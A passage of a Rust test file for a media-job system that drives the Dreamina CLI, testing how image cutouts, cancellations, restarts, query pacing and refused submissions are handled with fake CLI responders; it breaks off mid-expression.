        assert_eq!((waiting["status"].as_str(), waiting["waitingFor"].as_str()), (Some("running"), Some("signIn")), "{waiting}");
        let reason = waiting["waitReason"].as_str().unwrap_or_default();
        assert!(reason.contains("sign in again") && reason.contains("Extensions → Connectors"), "it says what to do and where: {waiting}");
    }
    assert!(cli.windows_of(&submit).len() >= 2, "it keeps asking");
    jobs.cancel(&stopped).await;
    let canceled = ended(&jobs, &stopped).await;
    assert_eq!(canceled["errorCode"], MEDIA_ALREADY_SUBMITTED, "{canceled}");
    assert!(canceled.get("waitingFor").is_none() && canceled.get("waitReason").is_none(), "{canceled}");
    cli.signed_out.store(false, Ordering::SeqCst);
    cli.done.lock().unwrap().push(submit);
    let done = ended(&jobs, &job).await;
    assert_eq!(done["status"], "done", "{done}");
    assert!(done.get("waitingFor").is_none() && done.get("waitReason").is_none(), "{done}");
}

/// How a cutout ends under [`CutoutEnds`].
#[derive(Clone, Copy, Debug)]
enum CutoutEnd {
    /// Dreamina holds no record of it and says it could be submitted again.
    Unknown,
    /// Dreamina reports it failed.
    Failed,
    /// Dreamina reports it canceled.
    Canceled,
    /// It ends with no picture.
    Empty,
    /// The picture to cut out cannot be uploaded.
    Unimported,
}

/// A CLI whose cutout ends as `end`, everything else as [`FakeCli`] answers.
struct CutoutEnds {
    inner: Arc<FakeCli>,
    end: CutoutEnd,
}

#[async_trait]
impl DreaminaCli for CutoutEnds {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.inner.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        let cutout_sent = self.inner.calls().iter().any(|call| call.starts_with(&["node".to_owned(), "cutout".to_owned()]));
        if cutout_sent && args.starts_with(&["operation".to_owned(), "wait".to_owned()]) {
            match self.end {
                CutoutEnd::Unknown => {
                    return ok(json!({ "state": "unknown", "resources": [], "submission": { "state": "absent", "resubmittable": true } }));
                }
                CutoutEnd::Failed => {
                    return ok(json!({ "state": "failed", "resources": [{ "resourceId": "lost", "state": "failed", "message": "No subject was found." }] }));
                }
                CutoutEnd::Canceled => return ok(json!({ "state": "canceled", "resources": [] })),
                CutoutEnd::Empty => return ok(json!({ "state": "succeeded", "resources": [] })),
                CutoutEnd::Unimported => {}
            }
        }
        if matches!(self.end, CutoutEnd::Unimported) && args.starts_with(&["resource".to_owned(), "upload".to_owned()]) {
            return CliReply {
                exit: 1,
                timed_out: false,
                body: json!({ "ok": false, "error": { "code": 1, "message": "The upload was refused." } }),
                output: String::new(),
            };
        }
        self.inner.run(args, timeout, cancel).await
    }
}

/// A picture asked for without its background whose cutout does not happen, whatever the cause, is handed over with its
/// background and a warning that says so and why; none is handed over as transparent, and no cutout is sent twice.
#[tokio::test]
async fn a_cutout_that_does_not_happen_hands_over_the_picture_with_its_background_and_says_why() {
    let said = |media: &GeneratedMedia, number: usize| media.outputs[number].meta.get("warning").and_then(Value::as_str).unwrap_or_default().to_owned();
    for (end, why) in [
        (CutoutEnd::Unknown, "holds no record"),
        (CutoutEnd::Failed, "No subject was found"),
        (CutoutEnd::Empty, "without a result"),
        (CutoutEnd::Unimported, "The upload was refused"),
    ] {
        let dir = tempfile::tempdir().unwrap();
        let inner = FakeCli::new(6);
        let dreamina = stationary(Arc::new(CutoutEnds { inner: inner.clone(), end }), dir.path(), mixdog_rt::testing::tokens().durability_io);
        dreamina.set(&json!({ "connected": true })).await.unwrap();
        let media = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "background": "transparent" })).await.unwrap();
        assert_eq!((media.outputs.len(), media.credits), (1, Some(6)), "{end:?}: the picture as made, with only its generation spent");
        let warning = said(&media, 0);
        assert!(warning.contains("with its background, not transparent") && warning.contains(why), "{end:?}: {warning}");
        assert!(runs_of(&inner, &["node", "cutout"]).len() <= 1, "{end:?}: no cutout is sent twice");
    }

    let (_dir, cli, dreamina) = connected(6).await;
    cli.refuse_cutout.store(true, Ordering::SeqCst);
    let refused = generate_image(&dreamina, json!({ "background": "transparent" })).await.unwrap();
    assert!(said(&refused, 0).contains("with its background, not transparent"), "{}", said(&refused, 0));

    let (_dir, cli, dreamina) = connected(6).await;
    dreamina.set(&json!({ "creditLimit": 12 })).await.unwrap();
    let over = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "count": 2, "background": "transparent" })).await.unwrap();
    assert_eq!(runs_of(&cli, &["node", "cutout"]).len(), 1);
    assert!(said(&over, 0).is_empty(), "the first picture is cut out: {}", said(&over, 0));
    let warning = said(&over, 1);
    assert!(warning.contains("picture 2 of 2") && warning.contains("credit limit"), "{warning}");
    let whole = over.warning.unwrap_or_default();
    assert!(whole.contains("picture 2 of 2") && whole.contains("credit limit"), "the job's warning names it: {whole}");
}

/// A job whose cutout did not happen settles with the picture as made, and its status and saved result both say the
/// background was not removed and why.
#[tokio::test]
async fn a_job_whose_cutout_did_not_happen_says_so_in_its_status_and_result() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let (dir, cli, dreamina) = connected(6).await;
    cli.refuse_cutout.store(true, Ordering::SeqCst);
    let store = Arc::new(MediaStore::new(dir.path(), io));
    let jobs = MediaJobs::new(store.clone(), DreaminaTestGenerator::new(dreamina), Some(4));
    let request = json!({ "lane": DREAMINA_LANE, "kind": "image", "model": "seedream_4.5", "prompt": "a paper fox",
        "options": { "aspectRatio": "1:1", "resolution": "2K", "background": "transparent" } });
    let id = jobs.start(&request).await.unwrap()["id"].as_str().unwrap().to_owned();
    let settled = settle_job(&jobs, &id).await;
    assert_eq!(settled["status"], "done", "{settled}");
    assert!(settled["warning"].as_str().is_some_and(|warning| warning.contains("with its background, not transparent")), "{settled}");
    let saved = store.assets_of_job(&id).unwrap();
    assert!(saved[0]["warning"].as_str().is_some_and(|warning| warning.contains("not transparent")), "{saved:?}");
}

/// Starts a transparent picture as a job on `dreamina`.
async fn transparent_job(jobs: &Arc<MediaJobs>, count: u64) -> String {
    let request = json!({ "lane": DREAMINA_LANE, "kind": "image", "model": "seedream_4.5", "prompt": "a paper fox",
        "options": { "aspectRatio": "1:1", "resolution": "2K", "count": count, "background": "transparent" } });
    jobs.start(&request).await.unwrap()["id"].as_str().unwrap().to_owned()
}

/// A store whose ids run `id-0` (the job), `id-1`, … (its pictures), and whose pictures `id-{n}` for each `n` of `blocked`
/// cannot be saved until [`unblock`] removes the folders returned.
fn store_blocking(dir: &std::path::Path, blocked: &[usize]) -> (Arc<MediaStore>, Vec<PathBuf>) {
    let seq = Arc::new(AtomicUsize::new(0));
    let marks = Marks { now: Arc::new(|| 1_000), id: Arc::new(move || format!("id-{}", seq.fetch_add(1, Ordering::SeqCst))) };
    let date = mixdog_js::time::local_fields(1_000.0).unwrap();
    let day = dir.join("media/assets/images/dreamina/seedream_4.5").join(format!("{}-{:02}-{:02}", date.year, date.month, date.day));
    let blockers: Vec<PathBuf> = blocked.iter().map(|n| day.join(format!("id-{n}.png"))).collect();
    for blocker in &blockers {
        std::fs::create_dir_all(blocker).unwrap();
        std::fs::write(blocker.join("keep"), b"block").unwrap();
    }
    (Arc::new(MediaStore::with_marks(dir, mixdog_rt::testing::tokens().durability_io, marks)), blockers)
}

fn unblock(blockers: &[PathBuf]) {
    for blocker in blockers {
        std::fs::remove_dir_all(blocker).unwrap();
    }
}

/// A restart after a job's cutout stage handed its picture over with the background, before the picture was saved,
/// finishes that handover with the same warning: no cutout is queried, submitted or collected, and the removal Dreamina
/// may still finish stays on the canvas.
#[tokio::test]
async fn a_restart_after_a_handover_neither_queries_nor_submits_a_cutout_and_finishes_the_handover() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let (store, blockers) = store_blocking(dir.path(), &[1]);
    let inner = FakeCli::new(6);
    let dreamina = stationary(Arc::new(CutoutEnds { inner: inner.clone(), end: CutoutEnd::Unknown }), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(store, DreaminaTestGenerator::new(dreamina), Some(4));
    let id = transparent_job(&jobs, 1).await;
    let interrupted = settle_job(&jobs, &id).await;
    assert_eq!(interrupted["status"], "failed", "its picture could not be saved: {interrupted}");
    assert!(deleted_nodes(&inner).is_empty(), "nothing comes off the canvas: {:?}", deleted_nodes(&inner));

    unblock(&blockers);
    let restarted_cli = FakeCli::new(6);
    let store = Arc::new(MediaStore::new(dir.path(), io));
    let restarted = MediaJobs::new(store.clone(), DreaminaTestGenerator::new(stationary(restarted_cli.clone(), dir.path(), io)), Some(4));
    let done = settle_job(&restarted, &id).await;
    assert_eq!(done["status"], "done", "{done}");
    let warning = done["warning"].as_str().unwrap_or_default();
    assert!(
        warning.contains("holds no record") && warning.contains("stays on your Dreamina canvas") && warning.contains("node_output"),
        "it says why and where the removal stays: {done}"
    );
    assert_eq!(store.assets_of_job(&id).unwrap().len(), 1);
    for step in ["operation wait", "node cutout", "node run"] {
        assert!(!restarted_cli.steps().contains(&step.to_owned()), "{step} after the handover: {:?}", restarted_cli.steps());
    }
    assert!(!read_submissions(&dir.path().join("media")).contains_key(&id), "its records go once the handover is saved");
    let base = value_of(&inner.call_of("node create"), "--node-id").to_owned();
    let mut deleted = restarted_cli.deleted.subscribe();
    tokio::time::timeout(Duration::from_secs(10), deleted.wait_for(|nodes| !nodes.is_empty())).await.expect("its generation comes off").unwrap();
    assert_eq!(deleted_nodes(&restarted_cli), [base], "the removal Dreamina may still finish stays on the canvas");
}

/// A three-picture job interrupted after two of its pictures were saved ends, after a restart, with three pictures and
/// the one warning its cutout stage gave, without taking up a cutout again.
#[tokio::test]
async fn a_three_picture_job_interrupted_after_two_saved_pictures_ends_with_three_and_one_warning() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let (store, blockers) = store_blocking(dir.path(), &[3]);
    let inner = FakeCli::new(6);
    let dreamina = stationary(inner.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    dreamina.set(&json!({ "creditLimit": 12 })).await.unwrap();
    let jobs = MediaJobs::new(store, DreaminaTestGenerator::new(dreamina), Some(4));
    let id = transparent_job(&jobs, 3).await;
    let interrupted = settle_job(&jobs, &id).await;
    assert_eq!((interrupted["status"].as_str(), interrupted["assetIds"].as_array().map(Vec::len)), (Some("failed"), Some(2)), "{interrupted}");
    let said = interrupted["warning"].as_str().unwrap_or_default().to_owned();
    assert!(said.contains("pictures 2 and 3 of 3") && said.matches("not transparent").count() == 1, "{interrupted}");

    unblock(&blockers);
    let restarted_cli = FakeCli::new(6);
    let store = Arc::new(MediaStore::new(dir.path(), io));
    let restarted = MediaJobs::new(store.clone(), DreaminaTestGenerator::new(stationary(restarted_cli.clone(), dir.path(), io)), Some(4));
    let done = settle_job(&restarted, &id).await;
    assert_eq!((done["status"].as_str(), done["assetIds"].as_array().map(Vec::len)), (Some("done"), Some(3)), "{done}");
    assert_eq!(store.assets_of_job(&id).unwrap().len(), 3, "the two saved before are not saved again");
    assert_eq!(done["warning"].as_str(), Some(said.as_str()), "the one warning of its cutout stage");
    for step in ["operation wait", "node cutout", "node run"] {
        assert!(!restarted_cli.steps().contains(&step.to_owned()), "{step} after the handover: {:?}", restarted_cli.steps());
    }
}

/// A five-picture job whose first removal Dreamina holds no record of, so the rest stop, says each reason once and
/// keeps whole where that removal stays on the canvas.
#[tokio::test]
async fn a_five_picture_handover_states_each_reason_once_and_keeps_its_canvas_notice_whole() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let dreamina = stationary(Arc::new(CutoutEnds { inner: inner.clone(), end: CutoutEnd::Unknown }), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(4));
    let id = transparent_job(&jobs, 5).await;
    let done = settle_job(&jobs, &id).await;
    assert_eq!(done["status"], "done", "{done}");
    let warning = done["warning"].as_str().unwrap_or_default();
    assert!(warning.contains("pictures 1, 2, 3, 4 and 5 of 5"), "{warning}");
    assert_eq!(warning.matches("holds no record").count(), 1, "a shared reason is said once: {warning}");
    assert!(
        warning.contains("stays on your Dreamina canvas") && warning.contains("node_output") && warning.ends_with("Mixdog does not collect it."),
        "the canvas notice is never the part cut: {warning}"
    );
}

/// A CLI after a restart: the generation's run has `count` results and the first cutout followed has its one; every
/// later cutout is followed until the following is canceled, and `waiting` is told when one is.
struct RecoveredCutouts {
    inner: Arc<FakeCli>,
    count: usize,
    waits: AtomicUsize,
    waiting: Arc<tokio::sync::Notify>,
}

#[async_trait]
impl DreaminaCli for RecoveredCutouts {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.inner.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        if args.starts_with(&["operation".to_owned(), "wait".to_owned()]) {
            self.inner.calls.lock().unwrap().push(args);
            return match self.waits.fetch_add(1, Ordering::SeqCst) {
                0 => {
                    let resources: Vec<Value> = (1..=self.count).map(|n| json!({ "resourceId": format!("resource-{n}"), "state": "succeeded" })).collect();
                    ok(json!({ "state": "succeeded", "resources": resources }))
                }
                1 => ok(json!({ "state": "succeeded", "resources": [{ "resourceId": "cut-1", "state": "succeeded" }] })),
                _ => {
                    self.waiting.notify_one();
                    if let Some(cancel) = cancel {
                        cancel.cancelled().await;
                    }
                    CliReply { exit: 20, timed_out: false, body: json!({ "ok": false, "data": { "state": "running" } }), output: String::new() }
                }
            };
        }
        self.inner.run(args, timeout, cancel).await
    }
}

/// A handover a recovery makes, after the cut first picture was saved, gives the job its own warning naming the
/// pictures handed over with their background, not the warning of whichever picture comes first.
#[tokio::test]
async fn a_handover_made_by_a_recovery_gives_the_job_the_warning_of_the_handover() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let (store, blockers) = store_blocking(dir.path(), &[2, 3]);
    let dreamina = stationary(FakeCli::new(6), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(store, DreaminaTestGenerator::new(dreamina), Some(4));
    let id = transparent_job(&jobs, 3).await;
    let interrupted = settle_job(&jobs, &id).await;
    assert_eq!((interrupted["status"].as_str(), interrupted["assetIds"].as_array().map(Vec::len)), (Some("failed"), Some(1)), "{interrupted}");
    assert!(interrupted.get("warning").is_none(), "every picture was cut out: {interrupted}");

    unblock(&blockers);
    let waiting = Arc::new(tokio::sync::Notify::new());
    let restarted_cli = Arc::new(RecoveredCutouts { inner: FakeCli::new(6), count: 3, waits: AtomicUsize::new(0), waiting: waiting.clone() });
    let soon_after = Marks { now: Arc::new(|| 2_000), ..Marks::default() };
    let store = Arc::new(MediaStore::with_marks(dir.path(), io, soon_after));
    let restarted = MediaJobs::new(store, DreaminaTestGenerator::new(stationary(restarted_cli, dir.path(), io)), Some(4));
    waiting.notified().await;
    restarted.cancel(&id).await;
    let done = settle_job(&restarted, &id).await;
    assert_eq!((done["status"].as_str(), done["assetIds"].as_array().map(Vec::len)), (Some("done"), Some(3)), "{done}");
    let warning = done["warning"].as_str().unwrap_or_default();
    assert!(
        warning.contains("pictures 2 and 3 of 3")
            && warning.contains("canceled while its removal was under way")
            && warning.contains("stays on your Dreamina canvas"),
        "{done}"
    );
}

/// A CLI whose cutout is followed until the following is canceled; `waiting` is told when it is.
struct HeldCutout {
    inner: Arc<FakeCli>,
    waiting: Arc<tokio::sync::Notify>,
}

#[async_trait]
impl DreaminaCli for HeldCutout {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.inner.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        let cutout_sent = self.inner.calls().iter().any(|call| call.starts_with(&["node".to_owned(), "cutout".to_owned()]));
        if cutout_sent && args.starts_with(&["operation".to_owned(), "wait".to_owned()]) {
            self.waiting.notify_one();
            if let Some(cancel) = cancel {
                cancel.cancelled().await;
            }
            return CliReply { exit: 20, timed_out: false, body: json!({ "ok": false, "data": { "state": "running" } }), output: String::new() };
        }
        self.inner.run(args, timeout, cancel).await
    }
}

/// A cutout canceled, on Dreamina or here, ends alike: the picture is handed over with its background and the answer says
/// the removal was canceled. One Dreamina reports canceled has ended and comes off the canvas; a cancel here stops only
/// the waiting, so that removal stays on the canvas, which the answer says, and only its record goes.
#[tokio::test]
async fn a_cutout_canceled_on_dreamina_or_here_hands_over_the_picture_saying_its_removal_was_canceled() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let dreamina = stationary(Arc::new(CutoutEnds { inner: inner.clone(), end: CutoutEnd::Canceled }), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let media = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "background": "transparent" })).await.unwrap();
    let warning = media.outputs[0].meta.get("warning").and_then(Value::as_str).unwrap_or_default();
    assert!(warning.contains("not transparent") && warning.contains("Dreamina reports its removal canceled"), "{warning}");

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let waiting = Arc::new(tokio::sync::Notify::new());
    let dreamina = stationary(Arc::new(HeldCutout { inner: inner.clone(), waiting: waiting.clone() }), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(4));
    let id = transparent_job(&jobs, 1).await;
    waiting.notified().await;
    jobs.cancel(&id).await;
    let settled = settle_job(&jobs, &id).await;
    assert_eq!(settled["status"], "done", "{settled}");
    let warning = settled["warning"].as_str().unwrap_or_default();
    assert!(warning.contains("canceled while its removal was under way") && warning.contains("stays on your Dreamina canvas"), "{settled}");
    assert!(!read_submissions(&dir.path().join("media")).contains_key(&id), "its records go with the handover");
    let base = value_of(&inner.call_of("node create"), "--node-id").to_owned();
    let mut deleted = inner.deleted.subscribe();
    tokio::time::timeout(Duration::from_secs(10), deleted.wait_for(|nodes| !nodes.is_empty())).await.expect("its generation comes off").unwrap();
    assert_eq!(deleted_nodes(&inner), [base], "the canceled removal stays on the canvas");
}

/// A job some of whose pictures kept their background names every one of them in one sentence of its answer.
#[tokio::test]
async fn a_job_names_every_picture_that_kept_its_background_in_one_sentence() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let (dir, _cli, dreamina) = connected(6).await;
    dreamina.set(&json!({ "creditLimit": 12 })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(4));
    let id = transparent_job(&jobs, 3).await;
    let settled = settle_job(&jobs, &id).await;
    assert_eq!(settled["status"], "done", "{settled}");
    let warning = settled["warning"].as_str().unwrap_or_default();
    assert!(warning.contains("pictures 2 and 3 of 3") && warning.contains("credit limit"), "{settled}");
    assert_eq!(warning.matches("not transparent").count(), 1, "one sentence, not one per picture: {warning}");
}

/// A batch that collects nothing fails as one run does: with the code of its runs left open (each unknown to Dreamina,
/// or still running at its last query), never as a failure of Dreamina's, and its records stay for the next start.
#[tokio::test]
async fn a_batch_that_collects_nothing_keeps_the_code_and_records_of_its_open_runs() {
    struct LastQuery;
    impl SubmissionHook for LastQuery {
        fn try_mark_submitted(&self) -> bool {
            true
        }
        fn clear_submitted(&self) {}
        fn follow_until(&self) -> Option<mixdog_rt::time::Instant> {
            Some(mixdog_rt::time::Instant::now())
        }
    }
    for (job, open) in [("job-batch-unknown", false), ("job-batch-running", true)] {
        let (_dir, cli, dreamina) = connected(8).await;
        let listed = if open { &cli.running } else { &cli.unknown };
        listed.lock().unwrap().extend(["0", "1", "2"].map(str::to_owned));
        let _guard = open.then(|| register_submitted_hook(job, Arc::new(LastQuery)));
        let mut options = json!({ "fps": 60 });
        options[JOB_ID_OPTION] = json!(job);
        let clips = [clip("video", "video/mp4", None), clip("video", "video/mp4", None), clip("video", "video/mp4", None)];
        let failure = generate(&dreamina, ("video", EDIT_INTERPOLATE), options, Vec::new(), &clips).await.unwrap_err();
        assert_eq!(failure.code.as_deref(), Some(MEDIA_ALREADY_SUBMITTED), "{job}: {}", failure.message);
        assert!(failure.message.contains("project-1"), "{job}: {}", failure.message);
        let journaled = dreamina.pending_submissions().await.remove(job).expect("its runs stay journaled");
        assert!(journaled.items.iter().all(|item| item.failed.is_none() && !item.collected), "{job}: {journaled:?}");
    }
}

/// A download under way when its run reaches the time Dreamina keeps it is not cut: the result is saved, and its records
/// go only then.
#[tokio::test(start_paused = true)]
async fn a_download_under_way_is_not_cut_when_its_run_reaches_the_time_dreamina_keeps_it() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let runs = left_charged(dir.path(), super::dreamina::RUN_RETENTION - Duration::from_secs(60), 1).await;
    let (job, submit) = runs[0].clone();
    let cli = Unfinished::new();
    cli.done.lock().unwrap().push(submit.clone());
    cli.downloads.send_replace(false);
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(stationary(cli.clone(), dir.path(), io)), Some(4));
    tokio::time::sleep(Duration::from_secs(2 * 3600)).await;
    assert_eq!(cli.windows_of(&submit), ["0"], "its result was found at once");
    assert_eq!(jobs.get(&job).unwrap()["errorCode"], MEDIA_TIMEOUT, "its download goes on past the time Dreamina keeps the run");
    assert!(read_submissions(&dir.path().join("media")).contains_key(&job), "its records stay while the result is on its way");
    cli.downloads.send_replace(true);
    let done = once(&jobs, &job, |job| job["status"] == "done").await;
    assert_eq!(done["status"], "done", "{done}");
    assert!(!read_submissions(&dir.path().join("media")).contains_key(&job), "its records go once the result is saved");
}

/// A run whose job has given up its lane slot is followed at a low rate: single queries, each after a longer pause.
#[tokio::test(start_paused = true)]
async fn a_charged_run_past_its_slot_time_is_followed_at_a_low_rate() {
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = Unfinished::new();
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(1));
    let request = json!({ "lane": DREAMINA_LANE, "kind": "image", "model": "seedream_4.5", "prompt": "a paper boat", "options": { "aspectRatio": "1:1", "resolution": "2K" } });
    let id = jobs.start(&request).await.unwrap()["id"].as_str().unwrap().to_owned();
    tokio::time::sleep(Duration::from_secs(50 * 60)).await;
    assert_eq!(jobs.get(&id).unwrap()["status"], "running");
    let submit = read_submissions(&dir.path().join("media"))[&id].submit_id.clone();
    // Every few seconds while pictures finish, then after pauses doubling to ten minutes.
    let queried = cli.windows_of(&submit).len();
    assert!((12..=20).contains(&queried), "{queried} queries");
}

/// A CLI whose runs each take the next of `lasting` seconds from their submission, and whose queries take a second.
struct TimedRuns {
    inner: Arc<FakeCli>,
    lasting: Mutex<std::vec::IntoIter<u64>>,
    submitted: Mutex<std::collections::HashMap<String, (tokio::time::Instant, Duration)>>,
    /// How long after its submission each query was made.
    asked: Mutex<Vec<Duration>>,
    /// How long after it finished each run was known to be finished.
    noticed: Mutex<Vec<Duration>>,
    under_way: AtomicUsize,
    most_at_once: AtomicUsize,
}

#[async_trait]
impl DreaminaCli for TimedRuns {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.inner.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        let now = tokio::time::Instant::now();
        if args.starts_with(&["node".to_owned(), "run".to_owned()]) {
            let lasts = Duration::from_secs(self.lasting.lock().unwrap().next().unwrap());
            self.submitted.lock().unwrap().insert(value_of(&args, "--submit-id").to_owned(), (now, lasts));
        }
        if args.starts_with(&["operation".to_owned(), "wait".to_owned()]) {
            let (submitted, lasts) = self.submitted.lock().unwrap()[&args[2]];
            self.asked.lock().unwrap().push(now - submitted);
            self.most_at_once.fetch_max(self.under_way.fetch_add(1, Ordering::SeqCst) + 1, Ordering::SeqCst);
            tokio::time::sleep(Duration::from_secs(1)).await;
            self.under_way.fetch_sub(1, Ordering::SeqCst);
            if now - submitted < lasts {
                return CliReply { exit: 20, timed_out: false, body: json!({ "ok": false, "data": { "state": "running" } }), output: String::new() };
            }
            self.noticed.lock().unwrap().push(submitted.elapsed() - lasts);
        }
        self.inner.run(args, timeout, cancel).await
    }
}

/// A line of pictures, ten at once, that take as long as Dreamina's do: each is asked about few times, none before any
/// can have finished, at most two at a time, and is known to be finished within seconds.
#[tokio::test(start_paused = true)]
async fn pictures_are_asked_about_when_they_finish() {
    // Twentieths of the time 740 picture jobs took, less the ten seconds around their run, out of order.
    // Each once: no picture's queries depend on those before it, and every job syncs its records to the real disk.
    let lasting: Vec<u64> = vec![44, 24, 60, 37, 51, 30, 41, 78, 34, 46, 28, 54, 39, 66, 32, 43, 56, 36, 48, 40];
    let count = lasting.len();
    let io = mixdog_rt::testing::tokens().durability_io;
    let dir = tempfile::tempdir().unwrap();
    let cli = Arc::new(TimedRuns {
        inner: FakeCli::new(6),
        lasting: Mutex::new(lasting.into_iter()),
        submitted: Mutex::default(),
        asked: Mutex::default(),
        noticed: Mutex::default(),
        under_way: AtomicUsize::new(0),
        most_at_once: AtomicUsize::new(0),
    });
    let dreamina = stationary(cli.clone(), dir.path(), io);
    dreamina.set_asks_at_once(false);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let jobs = MediaJobs::new(Arc::new(MediaStore::new(dir.path(), io)), DreaminaTestGenerator::new(dreamina), Some(10));
    let mut ids = Vec::new();
    for _ in 0..count {
        ids.push(jobs.start(&plain_picture()).await.unwrap()["id"].as_str().unwrap().to_owned());
    }
    for id in &ids {
        assert_eq!(ended(&jobs, id).await["status"], "done");
    }
    let (asked, mut noticed) = (cli.asked.lock().unwrap().clone(), cli.noticed.lock().unwrap().clone());
    noticed.sort();
    let queries = asked.len() as f64 / count as f64;
    let mean = noticed.iter().sum::<Duration>().as_secs_f64() / count as f64;
    let (median, most) = (noticed[count / 2].as_secs_f64(), noticed[count - 1].as_secs_f64());
    println!("{queries:.2} queries a picture; noticed after {mean:.1} s on average, {median:.1} s median, {most:.1} s at most");
    assert!(queries <= 5.0, "{queries} queries a picture");
    assert!(mean < 6.0 && median < 6.0, "noticed after {mean} s on average, {median} s median");
    assert!(asked.iter().all(|ago| *ago >= Duration::from_secs(20)), "{asked:?}");
    assert!(cli.most_at_once.load(Ordering::SeqCst) <= 2);
}

/// Dreamina under risk control as it answered on 2026-12-30: while `refusing`, a submission is refused, no operation is
/// on record for it and the node of a generation stays empty.
struct RiskControl {
    inner: Arc<FakeCli>,
    refusing: AtomicBool,
    /// Submissions made, and when.
    sent: Mutex<Vec<(String, tokio::time::Instant)>>,
    /// Submissions Dreamina holds no record of.
    refused: Mutex<Vec<String>>,
    empty: Mutex<Vec<String>>,
    /// The step refused.
    step: &'static str,
    /// The error it is refused with.
    answer: Mutex<&'static str>,
    /// Prices approved: every one after the first is answered once something was submitted.
    confirmed: AtomicUsize,
}

const REFUSED: &str = "Risk control rejected the request.";

impl RiskControl {
    fn new(step: &'static str) -> Arc<Self> {
        Arc::new(Self {
            inner: FakeCli::new(6),
            refusing: AtomicBool::new(true),
            sent: Mutex::default(),
            refused: Mutex::default(),
            empty: Mutex::default(),
            step,
            answer: Mutex::new(REFUSED),
            confirmed: AtomicUsize::new(0),
        })
    }

    fn sent(&self) -> usize {
        self.sent.lock().unwrap().len()
    }
}

#[async_trait]
impl DreaminaCli for RiskControl {
    async fn installed(&self) -> bool {
        true
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.inner.install(terminal, command).await
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        if args.starts_with(&["node".to_owned(), self.step.to_owned()]) {
            self.sent.lock().unwrap().push((value_of(&args, "--submit-id").to_owned(), tokio::time::Instant::now()));
            if self.refusing.load(Ordering::SeqCst) {
                self.refused.lock().unwrap().extend(values_of(&args, "--submit-id"));
                self.empty.lock().unwrap().extend(values_of(&args, "--node-id"));
                self.inner.calls.lock().unwrap().push(args);
                let answer = *self.answer.lock().unwrap();
                let body = json!({ "schemaVersion": "2", "ok": false, "error": { "code": 1, "message": answer } });
                return CliReply { exit: 1, timed_out: false, body, output: String::new() };
            }
        }
        if self.step == "run" && args.starts_with(&["node".to_owned(), "confirm".to_owned()]) && self.confirmed.fetch_add(1, Ordering::SeqCst) > 0 {
            while self.sent() == 0 {
                tokio::time::sleep(Duration::from_millis(1)).await;
            }
        }
        if args.starts_with(&["operation".to_owned(), "wait".to_owned()]) && self.refused.lock().unwrap().contains(&args[2]) {
            self.inner.calls.lock().unwrap().push(args);
            let body = json!({ "ok": false, "error": { "code": 40012, "message": "The operation outcome could not be confirmed.",
                "diagnostics": [{ "detail": "The service has no current record of this submission; it may be absent or expired." }] } });
            return CliReply { exit: 20, timed_out: false, body, output: String::new() };
        }
        if args.starts_with(&["node".to_owned(), "ls".to_owned()]) {
            assert_eq!(value_of(&args, "--status"), "empty");
            let offset: usize = value_of(&args, "--offset").parse().unwrap();
            self.inner.calls.lock().unwrap().push(args);
            let empty = self.empty.lock().unwrap().clone();
            let page: Vec<Value> =
